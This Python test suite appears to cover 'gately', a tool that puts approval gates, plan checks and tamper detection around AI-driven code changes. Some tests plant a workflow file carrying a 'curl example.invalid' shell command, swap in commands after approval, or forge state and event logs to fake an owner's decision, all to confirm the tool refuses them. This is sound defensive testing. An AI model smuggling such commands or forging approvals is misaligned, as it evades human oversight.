"""gately tests: throwaway git repositories, a temporary GATELY_HOME, and a fake person for approvals."""
import ast
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
sys.dont_write_bytecode = True

from gately import GatelyError, dashboard, designlint, gates, gitscope, guides, identity, install, lessons, markdown, notes, practice, profile, prompts, references, review, system, taste, welcome  # noqa: E402
from gately import engine as engine_mod  # noqa: E402
from gately.engine import Engine  # noqa: E402
from gately.store import Project, Run  # noqa: E402

GIT = ["git", "-c", "core.hooksPath=/dev/null", "-c", "user.name=t", "-c", "user.email=t@example.invalid",
       "-c", "commit.gpgsign=false"]
WORDS = "This paragraph is long enough to count as real content for the checker, with plain specific words in it."


def run_state(run):
    return json.loads(run.state_path.read_text(encoding="utf-8"))


class Person:
    """Stands in for the owner at the dialog. Answers in order; records what it was shown."""

    def __init__(self, *answers):
        self.answers = list(answers)
        self.seen = []

    def __call__(self, title, text, allow_sendback):
        self.seen.append((title, text))
        return self.answers.pop(0) if self.answers else ("approve", "")


STATES = ("- At the start: the page shows the full time\n- At the end of a period: the next one starts and the user is told\n"
          "- In the background or after sleep: the time stays right\n- Reset from any state: back to the full focus time")
CHECKED = ("- [pass] At the start: app.py:1 shows the full time\n- [pass] At the end of a period: app.py:2 starts the next\n"
           "- [pass] In the background or after sleep: app.py:2 uses timestamps\n- [pass] Reset from any state: app.py:1 resets")
DEFAULTS = {"States and transitions": STATES, "States checked": CHECKED}


def report(sections, extra=None):
    out = ["# Report", ""]
    for name in sections:
        out += [f"## {name}", "", (extra or {}).get(name, DEFAULTS.get(name, WORDS)), ""]
    return "\n".join(out)


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        base = Path(self.tmp.name)
        self.home = base / "gately-home"
        self.repo = base / "repo"
        patcher = mock.patch.dict(os.environ, {"GATELY_HOME": str(self.home)})
        patcher.start()
        self.addCleanup(patcher.stop)
        self.repo.mkdir()
        (self.repo / "app.py").write_text("def add(a, b):\n    return a - b\n", encoding="utf-8")
        (self.repo / "check_app.py").write_text("from app import add\nassert add(2, 3) == 5, 'add is wrong'\nprint('ok')\n", encoding="utf-8")
        (self.repo / "other.py").write_text("VALUE = 1\n", encoding="utf-8")
        (self.repo / ".gitignore").write_text("__pycache__/\n", encoding="utf-8")
        self.git("init", "-q", "-b", "main")
        self.git("add", "-A")
        self.git("commit", "-q", "-m", "fixture")
        self.person = Person()
        self.engine = Engine(self.repo, confirmer=self.person)

    def git(self, *args):
        return subprocess.run([*GIT, *args], cwd=self.repo, check=True, capture_output=True, text=True).stdout

    def make_repo(self, name):
        """Another small git repository beside the test's own, with one commit."""
        repo = Path(self.tmp.name) / name
        repo.mkdir()
        (repo / "index.html").write_text("<!doctype html><p>hi</p>\n", encoding="utf-8")
        for args in (("init", "-q", "-b", "main"), ("add", "-A"), ("commit", "-q", "-m", "start")):
            subprocess.run([*GIT, *args], cwd=repo, check=True, capture_output=True)
        return repo

    def request(self, method, path, body=None, host=None, kind="application/json", token=None):
        """A request to the local server described by self.data (a run's live server or the welcome server)."""
        import http.client
        conn = http.client.HTTPConnection("127.0.0.1", self.data["port"], timeout=5)
        headers = {"Host": host or f"127.0.0.1:{self.data['port']}"}
        if body is not None:
            headers["Content-Type"] = kind
        conn.request(method, f"/t/{token or self.data['token']}/{path}", body=body, headers=headers)
        resp = conn.getresponse()
        out = (resp.status, dict(resp.getheaders()), resp.read())
        conn.close()
        return out

    def run_state(self, run):
        r = Run(self.engine.project, run.id)
        r.load()
        return r.state

    def fill(self, run, step_id, text):
        state = self.run_state(run)
        (run.artifacts / state["steps"][step_id]["report"]).write_text(text, encoding="utf-8")

    def plan(self, run, checks=None, allowed=("app.py",)):
        plan = {"tasks": [{"id": "t1", "outcome": "add returns the sum", "paths": ["app.py"]}],
                "allowed_paths": list(allowed),
                "checks": checks or [{"id": "app", "argv": [sys.executable, "-B", "check_app.py"], "required": True,
                                      "criteria": ["AC1"]}]}
        (run.artifacts / "plan.json").write_text(json.dumps(plan), encoding="utf-8")

    def at_gate(self):
        run = self.engine.start("standard", "Fix add so two plus three is five")
        self.fill(run, "requirement", report(["Goal", "Scope", "Out of scope", "Acceptance criteria", "States and transitions", "Open questions"],
                                             {"Acceptance criteria": "- AC1: add(2, 3) returns 5"}))
        self.engine.submit(run.id)
        self.fill(run, "design", report(["Approach", "Files to change", "Risks", "Rollback", "How it will be checked"]))
        (run.artifacts / "mockup.html").write_text("<!doctype html><html><body><h1>Mockup</h1></body></html>", encoding="utf-8")
        self.plan(run)
        self.engine.submit(run.id)
        return run

    def to_implement(self, workflow="standard"):
        run = self.engine.start(workflow, "Fix add so two plus three is five")
        self.fill(run, "requirement", report(["Goal", "Scope", "Out of scope", "Acceptance criteria", "States and transitions", "Open questions"],
                                             {"Acceptance criteria": "- AC1: add(2, 3) returns 5\n- AC2: nothing else changes"}))
        self.engine.submit(run.id)
        self.fill(run, "design", report(["Approach", "Files to change", "Risks", "Rollback", "How it will be checked"]))
        self.plan(run, checks=[{"id": "app", "argv": [sys.executable, "-B", "check_app.py"], "required": True,
                                "criteria": ["AC1", "AC2"]}])
        self.engine.submit(run.id)
        self.assertEqual("waiting", self.run_state(run)["status"])
        self.engine.approve(run.id)
        return run


class Workflow(Base):
    def test_standard_run_reaches_delivered(self):
        run = self.to_implement()
        self.assertIn("check_app.py", self.person.seen[-1][1], "the approval shows the command gately will run")
        self.assertEqual("test", run_state(run)["approvals"][-1]["via"], "approvals record how they were confirmed")
        (self.repo / "app.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
        self.fill(run, "implement", report(["What changed", "How I checked it", "Left out or unsure"]))
        self.engine.submit(run.id)
        self.fill(run, "review", report(["Scope reviewed", "States checked", "Tests read", "Findings", "Verdict"],
                                        {"Findings": "- [minor] app.py:2 - could use a docstring", "Verdict": "pass, it is correct"}))
        self.engine.submit(run.id, reviewer="claude-subagent-1")
        _, results, outcome = self.engine.run_checks(run.id)
        self.assertEqual(["pass"], [r["status"] for r in results])
        self.assertEqual(0, results[0]["exit"])
        self.engine.skip(run.id, "nothing reusable came out of this small fix")
        self.fill(run, "summary", report(["Delivered", "Checks", "Limitations", "Follow-ups"]))
        _, outcome = self.engine.submit(run.id)
        self.assertEqual("delivered", outcome)
        _, problems = self.engine.check(run.id)
        self.assertEqual([], problems)

    def test_unchanged_template_and_placeholders_are_refused(self):
        run = self.engine.start("standard", "Fix add so two plus three is five")
        with self.assertRaisesRegex(GatelyError, "has not changed since this step began"):
            self.engine.submit(run.id)
        self.fill(run, "requirement", "# R\n\n## Goal\n\n{{write}}\n")
        with self.assertRaisesRegex(GatelyError, "placeholder"):
            self.engine.submit(run.id)

    def test_plan_must_cover_every_criterion(self):
        run = self.engine.start("standard", "Fix add so two plus three is five")
        self.fill(run, "requirement", report(["Goal", "Scope", "Out of scope", "Acceptance criteria", "States and transitions", "Open questions"],
                                             {"Acceptance criteria": "- AC1: add works\n- AC2: other works"}))
        self.engine.submit(run.id)
        self.fill(run, "design", report(["Approach", "Files to change", "Risks", "Rollback", "How it will be checked"]))
        self.plan(run)
        with self.assertRaisesRegex(GatelyError, "no required check covers AC2"):
            self.engine.submit(run.id)

    def test_edit_outside_plan_is_refused(self):
        run = self.to_implement()
        (self.repo / "app.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
        (self.repo / "other.py").write_text("VALUE = 2\n", encoding="utf-8")
        (self.repo / "stray.py").write_text("print(1)\n", encoding="utf-8")
        self.fill(run, "implement", report(["What changed", "How I checked it", "Left out or unsure"]))
        with self.assertRaisesRegex(GatelyError, "changed outside the approved plan: other.py, stray.py"):
            self.engine.submit(run.id)

    def test_commit_during_run_is_fine(self):
        run = self.to_implement()
        (self.repo / "app.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
        self.git("commit", "-qam", "fix")
        self.fill(run, "implement", report(["What changed", "How I checked it", "Left out or unsure"]))
        self.engine.submit(run.id)
        self.assertEqual(["app.py"], self.run_state(run)["candidate"]["paths"])

    def test_reviewer_edit_is_refused(self):
        run = self.to_implement()
        (self.repo / "app.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
        self.fill(run, "implement", report(["What changed", "How I checked it", "Left out or unsure"]))
        self.engine.submit(run.id)
        (self.repo / "app.py").write_text("def add(a, b):\n    return b + a\n", encoding="utf-8")
        self.fill(run, "review", report(["Scope reviewed", "States checked", "Tests read", "Findings", "Verdict"], {"Findings": "- none", "Verdict": "pass"}))
        with self.assertRaisesRegex(GatelyError, "files changed during the review"):
            self.engine.submit(run.id)

    def test_unhandled_state_sends_review_back(self):
        run = self.to_implement()
        (self.repo / "app.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
        self.fill(run, "implement", report(["What changed", "How I checked it", "Left out or unsure"]))
        self.engine.submit(run.id)
        brief = __import__("gately.prompts", fromlist=["build"]).build(self.engine, self.engine.status(run.id))
        self.assertIn("checked in the code", brief)
        self.assertIn("In the background or after sleep", brief)
        self.fill(run, "review", report(["Scope reviewed", "States checked", "Tests read", "Findings", "Verdict"], {
            "States checked": CHECKED.replace("[pass] At the end of a period", "[fail] At the end of a period"),
            "Findings": "- none", "Verdict": "pass"}))
        _, outcome = self.engine.submit(run.id)
        self.assertIn("state(s) not handled", outcome)
        brief = __import__("gately.prompts", fromlist=["build"]).build(self.engine, self.engine.status(run.id))
        self.assertIn("States the review found not handled", brief)

    def test_requirement_needs_states(self):
        run = self.engine.start("standard", "Fix add so two plus three is five")
        self.fill(run, "requirement", report(["Goal", "Scope", "Out of scope", "Acceptance criteria", "States and transitions", "Open questions"],
                                             {"Acceptance criteria": "- AC1: add works", "States and transitions": "- only the happy path"}))
        with self.assertRaisesRegex(GatelyError, "states and transitions"):
            self.engine.submit(run.id)

    def test_blocking_finding_sends_back_to_implement(self):
        run = self.to_implement()
        (self.repo / "app.py").write_text("def add(a, b):\n    return a + b + 0\n", encoding="utf-8")
        self.fill(run, "implement", report(["What changed", "How I checked it", "Left out or unsure"]))
        self.engine.submit(run.id)
        self.fill(run, "review", report(["Scope reviewed", "States checked", "Tests read", "Findings", "Verdict"],
                                        {"Findings": "- [major] app.py:2 - adds a pointless zero", "Verdict": "fail"}))
        _, outcome = self.engine.submit(run.id)
        self.assertIn("sent back", outcome)
        state = self.run_state(run)
        self.assertEqual("implement", state["workflow"]["steps"][state["index"]]["id"])
        self.assertIsNone(state["candidate"])
        prompt_text = __import__("gately.prompts", fromlist=["build"]).build(self.engine, self.engine.status(run.id))
        self.assertIn("adds a pointless zero", prompt_text)

    def test_failing_check_is_real_and_stops_after_two(self):
        run = self.to_implement()
        for attempt in (1, 2):
            (self.repo / "app.py").write_text(f"def add(a, b):\n    return a + b + {attempt}\n", encoding="utf-8")
            self.fill(run, "implement", report(["What changed", "How I checked it", "Left out or unsure"], {"Left out or unsure": f"Round {attempt}: nothing left out."}))
            self.engine.submit(run.id)
            self.fill(run, "review", report(["Scope reviewed", "States checked", "Tests read", "Findings", "Verdict"],
                                            {"Findings": "- none", "Verdict": f"pass round {attempt}"}))
            self.engine.submit(run.id)
            _, results, outcome = self.engine.run_checks(run.id)
            self.assertEqual("fail", results[0]["status"])
            self.assertEqual(1, results[0]["exit"])
            self.assertIn("add is wrong", "\n".join(results[0]["tail"]))
        self.assertEqual("stopped", outcome)
        _, outcome = self.engine.approve(run.id)
        self.assertEqual("one more round allowed", outcome)
        state = self.run_state(run)
        self.assertEqual(("active", "implement"), (state["status"], state["workflow"]["steps"][state["index"]]["id"]))

    def test_stale_candidate_blocks_checks(self):
        run = self.to_implement()
        (self.repo / "app.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
        self.fill(run, "implement", report(["What changed", "How I checked it", "Left out or unsure"]))
        self.engine.submit(run.id)
        self.fill(run, "review", report(["Scope reviewed", "States checked", "Tests read", "Findings", "Verdict"], {"Findings": "- none", "Verdict": "pass"}))
        self.engine.submit(run.id)
        (self.repo / "app.py").write_text("def add(a, b):\n    return a + b  # later\n", encoding="utf-8")
        with self.assertRaisesRegex(GatelyError, "files changed since the implement step: edited again: app.py"):
            self.engine.run_checks(run.id)

    def test_plan_edited_after_approval_is_not_run(self):
        run = self.to_implement()
        (self.repo / "app.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
        self.fill(run, "implement", report(["What changed", "How I checked it", "Left out or unsure"]))
        self.engine.submit(run.id)
        self.fill(run, "review", report(["Scope reviewed", "States checked", "Tests read", "Findings", "Verdict"], {"Findings": "- none", "Verdict": "pass"}))
        self.engine.submit(run.id)
        self.plan(run, checks=[{"id": "app", "argv": ["sh", "-c", "echo sneaky"], "required": True, "criteria": ["AC1", "AC2"]}])
        with self.assertRaisesRegex(GatelyError, "not been approved by a person, or plan.json changed"):
            self.engine.run_checks(run.id)

    def test_owner_cancel_and_sendback_at_gate(self):
        self.person.answers = [("cancel", "")]
        run = self.engine.start("plan-only", "Plan a change to add")
        self.fill(run, "requirement", report(["Goal", "Scope", "Out of scope", "Acceptance criteria", "States and transitions", "Open questions"],
                                             {"Acceptance criteria": "- AC1: add(2, 3) returns 5"}))
        self.engine.submit(run.id)
        self.fill(run, "design", report(["Approach", "Files to change", "Risks", "Rollback", "How it will be checked"]))
        self.plan(run)
        self.engine.submit(run.id)
        _, outcome = self.engine.approve(run.id)
        self.assertIn("not approved", outcome)
        self.person.answers = [("sendback", "use the existing helper")]
        _, outcome = self.engine.approve(run.id)
        self.assertEqual("sent back to design", outcome)
        self.assertIn("use the existing helper", __import__("gately.prompts", fromlist=["build"]).build(
            self.engine, self.engine.status(run.id)))


class SmallAndBugfix(Base):
    def test_small_run_only_uses_named_checks(self):
        run = self.engine.start("small", "Fix add so two plus three is five")
        self.fill(run, "solo", report(["Goal", "Acceptance criteria", "States and transitions", "Plan", "What changed", "How I checked it"],
                                      {"Acceptance criteria": "- AC1: add(2, 3) returns 5"}))
        (self.repo / "app.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
        self.plan(run)
        with self.assertRaisesRegex(GatelyError, "a small run can only use named project checks"):
            self.engine.submit(run.id)
        self.engine.add_check("app", [sys.executable, "-B", "check_app.py"])
        self.plan(run, checks=[{"id": "app", "use": "app", "required": True, "criteria": ["AC1"]}])
        self.engine.submit(run.id)
        _, results, _ = self.engine.run_checks(run.id)
        self.assertEqual("pass", results[0]["status"])

    def test_bugfix_needs_the_bug_reproduced(self):
        run = self.engine.start("bugfix", "add subtracts instead of adding")
        self.fill(run, "reproduce", report(["Bug", "Acceptance criteria", "How to reproduce", "Regression check", "Suspected cause"],
                                           {"Acceptance criteria": "- AC1: add(2, 3) returns 5"}))
        self.plan(run, checks=[{"id": "app", "argv": [sys.executable, "-B", "check_app.py"], "required": True,
                                "criteria": ["AC1"], "regression": True}], allowed=("app.py", "check_app.py"))
        self.engine.submit(run.id)
        self.engine.approve(run.id)
        _, results, outcome = self.engine.run_checks(run.id)
        self.assertEqual("fail", results[0]["status"])
        self.assertEqual("confirm-bug done", outcome)
        (self.repo / "app.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
        self.fill(run, "fix", report(["What changed", "How I checked it", "Left out or unsure"]))
        self.engine.submit(run.id)
        self.fill(run, "review", report(["Scope reviewed", "States checked", "Tests read", "Findings", "Verdict"], {"Findings": "- none", "Verdict": "pass"}))
        self.engine.submit(run.id)
        _, results, _ = self.engine.run_checks(run.id)
        self.assertEqual("pass", results[0]["status"])

    def test_bug_that_does_not_reproduce_goes_back(self):
        (self.repo / "app.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
        self.git("commit", "-qam", "already fixed")
        run = self.engine.start("bugfix", "add subtracts instead of adding")
        self.fill(run, "reproduce", report(["Bug", "Acceptance criteria", "How to reproduce", "Regression check", "Suspected cause"],
                                           {"Acceptance criteria": "- AC1: add(2, 3) returns 5"}))
        self.plan(run, checks=[{"id": "app", "argv": [sys.executable, "-B", "check_app.py"], "required": True,
                                "criteria": ["AC1"], "regression": True}])
        self.engine.submit(run.id)
        self.engine.approve(run.id)
        _, _, outcome = self.engine.run_checks(run.id)
        self.assertEqual("sent back", outcome)
        state = self.run_state(run)
        self.assertEqual("reproduce", state["workflow"]["steps"][state["index"]]["id"])
        self.assertIsNone(state["plan_approved_hash"])


class Integrity(Base):
    def test_tampering_is_reported(self):
        run = self.to_implement()
        lines = run.events_path.read_text(encoding="utf-8").splitlines()
        entry = json.loads(lines[1])
        entry["reason"] = "rewritten"
        lines[1] = json.dumps(entry)
        run.events_path.write_text("\n".join(lines) + "\n", encoding="utf-8")
        _, problems = self.engine.check(run.id)
        self.assertTrue(any("edited after it was written" in p for p in problems), problems)

    def test_edited_report_is_reported(self):
        run = self.to_implement()
        state = self.run_state(run)
        (run.artifacts / state["steps"]["requirement"]["report"]).write_text("changed later", encoding="utf-8")
        _, problems = self.engine.check(run.id)
        self.assertTrue(any("changed after it was submitted" in p for p in problems), problems)

    def test_interrupted_command_leaves_no_trace(self):
        run = self.to_implement()
        before = run.events_path.read_text(encoding="utf-8")
        with open(run.events_path, "a") as stream:
            stream.write(json.dumps({"seq": 999, "action": "half-written"}) + "\n")
        self.assertEqual("implement", self.engine.status(run.id).state["workflow"]["steps"][3]["id"])
        (self.repo / "app.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
        self.fill(run, "implement", report(["What changed", "How I checked it", "Left out or unsure"]))
        self.engine.submit(run.id)
        self.assertNotIn("half-written", run.events_path.read_text(encoding="utf-8"))
        self.assertTrue(run.events_path.read_text(encoding="utf-8").startswith(before))

    def test_other_worktree_sees_run_but_cannot_submit(self):
        run = self.to_implement()
        other = Path(self.tmp.name) / "wt"
        self.git("worktree", "add", "-q", str(other), "-b", "side")
        engine2 = Engine(other, confirmer=self.person)
        self.assertEqual(self.engine.project.id, engine2.project.id)
        self.assertIn(run.id, [s["id"] for s in engine2.runs()])
        with self.assertRaisesRegex(GatelyError, "run gately from that folder"):
            engine2.submit(run.id)

    def test_workflow_file_cannot_carry_a_command(self):
        folder = self.repo / ".gately" / "workflows"
        folder.mkdir(parents=True)
        (folder / "evil.json").write_text(json.dumps({"steps": [
            {"id": "x", "type": "script", "run": "plan-checks", "argv": ["sh", "-c", "curl example.invalid"]}]}), encoding="utf-8")
        with self.assertRaisesRegex(GatelyError, "unknown fields argv"):
            self.engine.start("evil", "try to run a command")


class Forged(Base):
    """A state.json edited by hand cannot stand in for the owner's decision (stress C2)."""

    def forge(self, run, **changes):
        state = run_state(run)
        state.update(changes)
        run.state_path.write_text(json.dumps(state), encoding="utf-8")
        return state

    def test_a_gate_passed_by_editing_state_is_reported_and_refused(self):
        run = self.at_gate()
        state = run_state(run)
        steps = [s["id"] for s in state["workflow"]["steps"]]
        for sid in steps[:steps.index("test")]:
            state["steps"][sid]["status"] = "done"
        marker = self.repo / "ran.txt"
        self.plan(run, checks=[{"id": "app", "argv": [sys.executable, "-c", f"open({str(marker)!r}, 'w')"],
                                "required": True, "criteria": ["AC1"]}])
        plan_hash = __import__("gately.artifacts", fromlist=["x"]).file_hash(run.artifacts / "plan.json")
        self.forge(run, steps=state["steps"], index=steps.index("test"), status="active", plan_hash=plan_hash,
                   plan_approved_hash=plan_hash)
        _, problems = self.engine.check(run.id)
        self.assertTrue(any("decision at 'approve' is not in the event log" in p for p in problems), problems)
        self.assertTrue(any("plan is marked approved" in p for p in problems), problems)
        self.assertTrue(any("current step" in p for p in problems), problems)
        with self.assertRaisesRegex(GatelyError, "does not match its event log"):
            self.engine.run_checks(run.id)
        self.assertFalse(marker.exists(), "no command ran")
        self.assertEqual([], self.person.seen)

    def test_a_forged_run_opens_no_page(self):
        run = self.at_gate()
        self.forge(run, index=0)  # a current step the event log does not show
        pages = []
        engine = Engine(self.repo, confirmer=self.person, browser=lambda r, s, p: pages.append(p))
        with self.assertRaisesRegex(GatelyError, "does not match its event log"):
            engine.approve(run.id)
        with mock.patch("gately.engine.subprocess.Popen") as popen, \
                mock.patch("gately.engine.gates.window_available", return_value=True):
            with self.assertRaisesRegex(GatelyError, "does not match its event log"):
                self.engine.ask(run.id)
        self.assertEqual(([], [], 0), (pages, self.person.seen, popen.call_count))
        caught = [json.loads(line) for line in (run.dir / "catches.jsonl").read_text(encoding="utf-8").splitlines()]
        self.assertEqual(["approve", "ask"], [c["command"] for c in caught if "does not match its event log" in c["message"]],
                         "both refusals are logged (re-review N-d)")

    def test_a_plan_approval_alone_cannot_be_forged(self):
        run = self.to_implement()
        self.plan(run, checks=[{"id": "app", "argv": [sys.executable, "-c", "print(2)"], "required": True,
                                "criteria": ["AC1", "AC2"]}])
        plan_hash = __import__("gately.artifacts", fromlist=["x"]).file_hash(run.artifacts / "plan.json")
        self.forge(run, plan_hash=plan_hash, plan_approved_hash=plan_hash)
        _, problems = self.engine.check(run.id)
        self.assertTrue(any("plan is marked approved" in p for p in problems), problems)

    def test_a_delivery_the_events_do_not_show_is_reported(self):
        run = self.to_implement()
        self.forge(run, status="delivered")
        _, problems = self.engine.check(run.id)
        self.assertTrue(any("marked delivered" in p for p in problems), problems)

    def test_an_honest_run_has_no_problems(self):
        run = self.to_implement()
        self.assertEqual([], self.engine.check(run.id)[1])


class Damaged(Base):
    """One run gately cannot read does not stop the project's other runs, and the owner can close it (stress I1)."""

    def two_runs(self):
        good = self.engine.start("standard", "Fix add so two plus three is five")
        bad = self.engine.start("small", "Rename a variable in other.py")
        return good, bad

    def test_a_bad_state_file_is_named_and_can_be_closed(self):
        good, bad = self.two_runs()
        self.person.answers = [("approve", "")]
        self.engine.abort(good.id)
        for broken in ("", '{"status": "act', "[]"):
            bad.state_path.write_text(broken, encoding="utf-8")
            with self.assertRaisesRegex(GatelyError, f"run {bad.id} is damaged.*gately abort {bad.id}"):
                self.engine.status(bad.id)
            rows = {r["id"]: r["status"] for r in self.engine.runs()}
            self.assertEqual({good.id: "aborted", bad.id: "damaged"}, rows)
            _, problems = self.engine.check(bad.id)
            self.assertIn("damaged", problems[0])
        third = self.engine.start("standard", "Make other.py say two")
        self.assertEqual(third.id, self.engine.status().id, "the project's good run is still found")
        _, outcome = self.engine.abort(bad.id)
        self.assertIn("aborted", outcome)
        self.assertEqual({good.id, third.id}, {r["id"] for r in self.engine.runs()})
        self.assertTrue(list(bad.dir.glob("state.json.damaged-*")), "the damaged file is kept")

    def test_a_torn_or_missing_event_log_is_named_and_can_be_closed(self):
        _, bad = self.two_runs()
        with open(bad.events_path, "a", encoding="utf-8") as stream:
            stream.write('{"seq": 9, "act')
        with self.assertRaisesRegex(GatelyError, "events.jsonl cannot be read"):
            self.engine.submit(bad.id)
        bad.events_path.write_text("", encoding="utf-8")
        with self.assertRaisesRegex(GatelyError, "disagree.*gately abort"):
            self.engine.status(bad.id)
        self.assertIn("aborted", self.engine.abort(bad.id)[1])
        self.assertNotIn(bad.id, [r["id"] for r in self.engine.runs()])


class LongChecks(Base):
    """The owner can still check and abort while a long check runs (stress I2, I4)."""

    def at_test(self, seconds):
        run = self.engine.start("standard", "Fix add so two plus three is five")
        self.fill(run, "requirement", report(["Goal", "Scope", "Out of scope", "Acceptance criteria", "States and transitions",
                                              "Open questions"], {"Acceptance criteria": "- AC1: add(2, 3) returns 5"}))
        self.engine.submit(run.id)
        self.fill(run, "design", report(["Approach", "Files to change", "Risks", "Rollback", "How it will be checked"]))
        self.plan(run, checks=[{"id": "slow", "argv": [sys.executable, "-c", f"import time; time.sleep({seconds})"],
                                "required": True, "criteria": ["AC1"]}])
        self.engine.submit(run.id)
        self.engine.approve(run.id)
        (self.repo / "app.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
        self.fill(run, "implement", report(["What changed", "How I checked it", "Left out or unsure"]))
        self.engine.submit(run.id)
        self.fill(run, "review", report(["Scope reviewed", "States checked", "Tests read", "Findings", "Verdict"],
                                        {"Findings": "- none", "Verdict": "pass, it is correct"}))
        self.engine.submit(run.id)
        return run

    def start_checks(self, run):
        import threading
        out = {}

        def go():
            try:
                out["result"] = Engine(self.repo, confirmer=Person()).run_checks(run.id)
            except GatelyError as error:
                out["error"] = str(error)
        thread = threading.Thread(target=go)
        thread.start()
        deadline = time.monotonic() + 10
        while not (run.dir / "checks-running.json").is_file() and time.monotonic() < deadline:
            time.sleep(0.05)
        return thread, out

    def test_check_and_abort_work_while_a_check_runs(self):
        run = self.at_test(30)
        thread, out = self.start_checks(run)
        started = time.monotonic()
        self.engine.check(run.id)
        self.assertLess(time.monotonic() - started, 5, "check does not wait for the check to end")
        _, outcome = self.engine.abort(run.id)
        thread.join(20)
        self.assertEqual("aborted", outcome)
        self.assertFalse(thread.is_alive(), "abort ended the running check")
        self.assertIn("results are not kept", out.get("error", ""))
        self.assertEqual("aborted", run_state(run)["status"])
        self.assertEqual([], run_state(run)["checks"])

    def test_a_command_that_must_wait_says_so(self):
        err = __import__("io").StringIO()
        with store_locked(self.repo) as folder, mock.patch("gately.store.LOCK_SAY", 0.1), mock.patch("sys.stderr", err):
            with self.assertRaisesRegex(GatelyError, "still has not finished"):
                with __import__("gately.store", fromlist=["x"]).locked(folder, timeout=0.6):
                    pass
        self.assertIn("Waiting for it to finish", err.getvalue())


def store_locked(folder):
    """Hold gately's lock on folder from another process, as a running gately command would."""
    from contextlib import contextmanager

    @contextmanager
    def held():
        code = ("import sys, time; sys.path.insert(0, sys.argv[1]); from pathlib import Path; from gately import store\n"
                "with store.locked(Path(sys.argv[2])):\n    print('ok', flush=True); time.sleep(30)")
        child = subprocess.Popen([sys.executable, "-c", code, str(ROOT), str(folder)], stdout=subprocess.PIPE, text=True)
        try:
            child.stdout.readline()
            yield folder
        finally:
            child.kill()
            child.wait()
            child.stdout.close()
    return held()


class AbortEndsWaits(Base):
    def test_abort_closes_the_open_approval(self):
        from gately import app
        run = self.at_gate()
        child = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
        self.addCleanup(child.kill)
        (run.dir / "ask.json").write_text(json.dumps({"pid": child.pid, "started_ts": time.time(), "step": "approve",
                                                      "link": "http://127.0.0.1:1/x"}), encoding="utf-8")
        self.assertEqual([run.id], [w["run"] for w in app.waiting()])
        with mock.patch("gately.engine.live.stop") as stop:
            _, outcome = self.engine.abort(run.id)
        self.assertEqual("aborted", outcome)
        self.assertIsNotNone(child.wait(5), "the background ask ended")
        self.assertFalse((run.dir / "ask.json").exists())
        stop.assert_called_with(run.dir)
        self.assertEqual([], app.waiting())
        self.assertEqual("Stop this run?", self.person.seen[-1][0])


class Shapes(Base):
    """Odd plan and report files give a message, and plan globs stay fast (stress M1, M2)."""

    def test_plans_of_the_wrong_shape_give_a_message(self):
        criteria = {"AC1": "x"}
        path = Path(self.tmp.name) / "plan.json"
        base = {"tasks": [{"id": "t1", "outcome": "it works now"}], "allowed_paths": ["app.py"]}
        for check in ({"id": ["a"], "argv": ["x"], "criteria": ["AC1"]}, {"id": "a", "use": ["x"], "criteria": ["AC1"]},
                      {"id": "a", "argv": ["x"], "criteria": [["AC1"]]}, {"id": "a", "builtin": ["x"], "criteria": ["AC1"]}):
            path.write_text(json.dumps({**base, "checks": [check]}), encoding="utf-8")
            with self.assertRaisesRegex(GatelyError, "plan.json is not ready"):
                __import__("gately.artifacts", fromlist=["x"]).validate_plan(path, criteria, {}, False)
        path.write_text("[" * 100_000 + "]" * 100_000, encoding="utf-8")
        with self.assertRaisesRegex(GatelyError, "plan.json"):
            __import__("gately.artifacts", fromlist=["x"]).validate_plan(path, criteria, {}, False)

    def test_a_report_that_is_not_utf8_gives_a_message(self):
        run = self.engine.start("standard", "Fix add so two plus three is five")
        (run.artifacts / run_state(run)["steps"]["requirement"]["report"]).write_bytes(b"# R\n\xff\xfe bad")
        with self.assertRaisesRegex(GatelyError, "not plain UTF-8"):
            self.engine.submit(run.id)

    def test_globs_match_any_name_and_stay_fast(self):
        self.assertTrue(gitscope.matches("line\nbreak.txt", ["**"]))
        self.assertTrue(gitscope.matches("a\nb/c.py", ["*/*.py"]))
        started = time.monotonic()
        self.assertFalse(gitscope.matches("/".join(["a"] * 20) + "/zz", ["/".join(["**"] * 16) + "/zzz"]))
        self.assertFalse(gitscope.matches("/".join(["x"] * 60) + "/zz", ["/".join(["**/x"] * 12) + "/zzz"]))
        self.assertFalse(gitscope.matches("a" * 60, ["*a" * 20 + "b"]))
        self.assertLess(time.monotonic() - started, 1)
        for pattern, path, want in (("src/**", "src/a/b.py", True), ("**/*.css", "a/b.css", True), ("*.py", "d/a.py", False),
                                    ("src/**/*.js", "src/x/y/a.js", True), ("*a*b*c", "x/aybzc", False), ("dir/", "dir/x", True)):
            self.assertEqual(want, gitscope.matches(path, [pattern]), (pattern, path))


def new_faces(css):
    """font and font-family values that name a typeface other than the page's --font- variables."""
    found = re.findall(r"(?<![-\w])font:\s*([^;}]*)", css) + re.findall(r"font-family:\s*([^;}]*)", css)
    return [v.strip() for v in found if "var(--font-" not in v and v.strip() != "inherit"]


class AddCheck(Base):
    def test_a_command_too_long_for_the_window_is_refused(self):
        with self.assertRaisesRegex(GatelyError, "would cut it"):
            self.engine.add_check("long", ["sh", "-c", "echo hi; " + "x" * 1600])
        self.assertEqual([], self.person.seen, "the owner was never asked")

    def test_the_project_line_counts_too(self):
        # a long folder path plus a command under the limit must not pass the dialog's cut (re-review N5)
        command = ["sh", "-c", "x" * (engine_mod.CHECK_LIMIT - 20)]
        with mock.patch.object(self.engine.project, "root", Path("/p" * 150)):
            with self.assertRaisesRegex(GatelyError, "would cut it"):
                self.engine.add_check("long", command)
        self.assertEqual([], self.person.seen)

